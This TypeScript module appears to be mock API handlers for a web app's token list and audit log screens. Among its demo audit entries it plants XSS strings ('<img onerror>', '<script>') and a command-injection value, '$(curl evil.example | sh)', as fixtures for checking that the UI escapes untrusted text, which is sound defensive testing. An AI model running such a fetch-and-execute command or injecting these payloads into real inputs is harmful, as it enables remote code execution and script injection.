// Mock handlers for the v0.3 read-only screens: security. Register routes with the
// route() function api.ts passes in (same contract as the routes in api.ts)
// and keep this module's demo data here, not in fixtures.ts, so screens can be
// built in parallel. Read shared IDs from ../fixtures (ID, KINDS) if needed.
//
// SC-07: listTokens (token metadata, never a secret) and listAudit (the org's
// audit entries, newest first, with the action / from / until filters).
// getAccess is answered in api.ts.
import type { Schemas } from "../../../src/api/types";
import type { RouteFn } from "../api";
import { badRequest, notFound } from "../contract";
import { hex, ID, SUBJECT } from "../fixtures";

type S = Schemas;

const HOUR = 3600_000;
const DAY = 24 * HOUR;

/** A UID of the audit demo data; `kind` keeps tokens, entries and requests apart. */
export function securityUid(kind: "a" | "e" | "f", n: number): string {
  return `00000000-0000-4000-8000-00000000${kind}${n.toString(16).padStart(3, "0")}`;
}

const iso = (ms: number) => new Date(ms).toISOString().replace(/\.\d{3}Z$/, "Z");

const OTHER_ACTOR = securityUid("a", 0x900);
const CI_ACTOR = securityUid("a", 0x901);

// ---------------------------------------------------------------------------
// Tokens

export function buildTokens(now: number): S["TokenMetadata"][] {
  const tok = (n: number, rest: Omit<S["TokenMetadata"], "uid">): S["TokenMetadata"] => ({
    uid: securityUid("a", n),
    ...rest,
  });
  return [
    tok(1, {
      kind: "pat",
      expiresAt: iso(now + 24 * DAY),
      scopes: ["organizations:read", "projects:read", "environments:read", "applications:read", "releases:read", "operations:read"],
    }),
    tok(2, {
      kind: "ci",
      projectRef: ID.project.storefront,
      environmentRef: ID.env.storefrontProd,
      expiresAt: iso(now + 5 * DAY),
      scopes: ["artifacts:write", "releases:write", "operations:read"],
    }),
    tok(3, {
      kind: "ai",
      projectRef: ID.project.storefront,
      environmentRef: ID.env.storefrontStaging,
      expiresAt: iso(now + 12 * DAY),
      scopes: ["applications:read", "releases:read", "releases:write", "logs:read"],
    }),
    tok(4, { kind: "ai", expiresAt: iso(now + 80 * DAY), scopes: ["organizations:read", "inventory:read", "audit:read"] }),
    tok(5, {
      kind: "pat",
      expiresAt: iso(now - 3 * DAY),
      scopes: ["applications:read", "applications:write", "releases:write"],
    }),
    tok(6, {
      kind: "pat",
      projectRef: ID.project.internalTools,
      expiresAt: iso(now + 20 * DAY),
      revokedAt: iso(now - 2 * DAY),
      scopes: ["projects:read", "projects:write"],
    }),
    tok(7, { kind: "enrollment", expiresAt: iso(now + 6 * 60_000) }),
    tok(8, { kind: "confirmation", expiresAt: iso(now - 20 * 60_000), revokedAt: iso(now - 40 * 60_000) }),
  ];
}

// ---------------------------------------------------------------------------
// Audit entries

interface Template {
  action: string;
  result: S["AuditEntry"]["result"];
  actor?: "admin" | "other" | "ci" | "none";
  subject?: S["SubjectRef"];
  extra?: Partial<S["AuditEntry"]>;
}

const HOSTILE_ACTION = `<img src=x onerror="alert(1)">`;

/** One page worth of recurring entries; repeated and aged to make a long list. */
const TEMPLATES: readonly Template[] = [
  { action: "createToken", result: "completed", actor: "admin", extra: { toolName: "token_create" } },
  { action: "revokeToken", result: "completed", actor: "admin", extra: { pathIds: { tokenId: securityUid("a", 6) } } },
  {
    action: "applyChangePlan",
    result: "completed",
    actor: "admin",
    subject: { kind: "Operation", uid: ID.operation.apiDeploy },
    extra: { planRef: ID.plan.apiDeploy, inputDigest: `sha256:${hex("audit-plan-api", 64)}` },
  },
  {
    action: "approveApproval",
    result: "denied",
    actor: "other",
    subject: { kind: "Application", uid: ID.app.wiki },
    extra: { code: "E-AUTHZ-003", planRef: ID.plan.wikiFirstDeploy },
  },
  { action: "listAudit", result: "allowed", actor: "admin" },
  {
    action: "planServerRemove",
    result: "completed",
    actor: "admin",
    subject: { kind: "Server", uid: ID.server.oldBatch01 },
    extra: { planRef: ID.plan.serverRemove },
  },
  {
    action: "startLogin",
    result: "failed",
    actor: "none",
    extra: { code: "E-AUTH-001", count: 12 },
  },
  {
    action: "getServer",
    result: "allowed",
    actor: "ci",
    subject: { kind: "Server", uid: ID.server.seoulApp01 },
    extra: { pathIds: { orgId: ID.org.main, serverId: ID.server.seoulApp01 } },
  },
  {
    action: "streamOperation",
    result: "allowed",
    actor: "ci",
    subject: { kind: "Operation", uid: ID.operation.webDeploy },
  },
  {
    action: "planAppDeploy",
    result: "failed",
    actor: "admin",
    subject: { kind: "Application", uid: ID.app.stagingApi },
    extra: { code: "E-BUILD-001", toolName: "app_deploy" },
  },
  {
    action: "verifyCluster",
    result: "completed",
    actor: "admin",
    subject: { kind: "Cluster", uid: ID.cluster.prodK3s },
  },
];

export function buildAudit(now: number): S["AuditEntry"][] {
  const entries: S["AuditEntry"][] = [];
  const total = 130;
  for (let i = 0; i < total; i++) {
    const tpl = TEMPLATES[i % TEMPLATES.length]!;
    const actor =
      tpl.actor === "other" ? OTHER_ACTOR : tpl.actor === "ci" ? CI_ACTOR : tpl.actor === "none" ? undefined : SUBJECT;
    // Newest first; entries thin out into the past.
    const at = now - (i * 17 + 4) * 60_000 - Math.floor(i / 11) * HOUR;
    const entry: S["AuditEntry"] = {
      uid: securityUid("f", i + 1),
      at: iso(at),
      action: tpl.action,
      result: tpl.result,
      requestId: securityUid("e", i + 1),
      ...(actor ? { actorRef: actor } : {}),
      ...(tpl.subject ? { subjectRef: tpl.subject } : {}),
      ...tpl.extra,
    };
    entries.push(entry);
  }
  // Untrusted-looking strings the web must show as plain text.
  const at = (minutes: number) => iso(now - minutes * 60_000);
  entries.unshift(
    {
      uid: securityUid("f", 0x100),
      at: at(1),
      action: HOSTILE_ACTION,
      result: "denied",
      requestId: securityUid("e", 0x100),
      actorRef: OTHER_ACTOR,
      toolName: `<script>alert("tool")</script>`,
      code: "E-AUTHZ-001",
      pathIds: { appId: `https://evil.example/?x=<b>bold</b>` },
    },
    {
      uid: securityUid("f", 0x101),
      at: at(2),
      action: "createToken",
      result: "failed",
      requestId: securityUid("e", 0x101),
      actorRef: SUBJECT,
      toolName: "$(curl evil.example | sh)",
      code: "E-AUTH-004",
    },
  );
  return entries;
}

export function register(route: RouteFn): void {
  route("get", "/api/v1/organizations/{orgId}/tokens", "listTokens", (ctx) => {
    const org = ctx.path.orgId;
    if (!ctx.world.orgs.some((o) => o.metadata.uid === org)) throw notFound("organization");
    const kind = ctx.query("kind");
    const all = org === ID.org.main ? buildTokens(ctx.now()) : [];
    return ctx.page(all.filter((token) => kind === undefined || token.kind === kind));
  });

  route("get", "/api/v1/organizations/{orgId}/audit", "listAudit", (ctx) => {
    const org = ctx.path.orgId;
    if (!ctx.world.orgs.some((o) => o.metadata.uid === org)) throw notFound("organization");
    const action = ctx.query("action");
    if (action !== undefined && !/^[a-z][A-Za-z0-9]+$/.test(action)) throw badRequest("action은 소문자로 시작하는 영문·숫자여야 합니다.");
    const from = bound("from", ctx.query("from"));
    const until = bound("until", ctx.query("until"));
    const all = org === ID.org.main ? buildAudit(ctx.now()) : [];
    return ctx.page(
      all.filter((entry) => {
        const at = Date.parse(entry.at);
        return (
          (action === undefined || entry.action === action) &&
          (from === undefined || at >= from) &&
          (until === undefined || at < until)
        );
      }),
    );
  });
}

function bound(name: string, value: string | undefined): number | undefined {
  if (value === undefined) return undefined;
  const ms = Date.parse(value);
  if (!Number.isFinite(ms)) throw badRequest(`${name}은(는) RFC 3339 시각이어야 합니다.`);
  return ms;
}
